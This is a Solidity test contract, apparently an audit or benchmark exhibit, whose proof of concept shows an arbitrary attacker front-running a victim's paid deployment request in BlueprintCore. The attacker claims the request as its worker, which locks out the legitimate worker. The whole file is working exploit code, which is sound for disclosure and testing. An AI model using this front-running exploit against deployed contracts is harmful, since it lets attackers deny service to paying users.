// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../src/BlueprintCore.sol";

contract Exploit_446_L06_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xA77AC4);

    function _prepare() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 pid, string memory prop) private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createAgentWithToken(pid, prop, address(0), "server", address(mockToken));
    }

    function exploit() internal override {
        _prepare();
        _attacker(ATTACKER);
        _victim(VICTIM);
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");

        // Before probe: legitimate worker picks up a fresh issued request.
        bytes32 req1 = _createRequest(pid1, "proposal-1");
        vm.prank(workerAddress);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid1, req1))
        );
        assertTrue(okBefore, "before probe failed");

        // Victim creates a second high-value request; attacker intercepts it first.
        bytes32 req2 = _createRequest(pid2, "proposal-2");
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        (, address pickedBy) = blueprint.requestDeploymentStatus(req2);
        assertEq(pickedBy, ATTACKER, "attacker not recorded as pickup worker");

        // After probe: legitimate worker can no longer pick up the fresh request.
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, req2))
        );
        assertFalse(okAfter, "after probe succeeded: request was not blocked");
    }
}
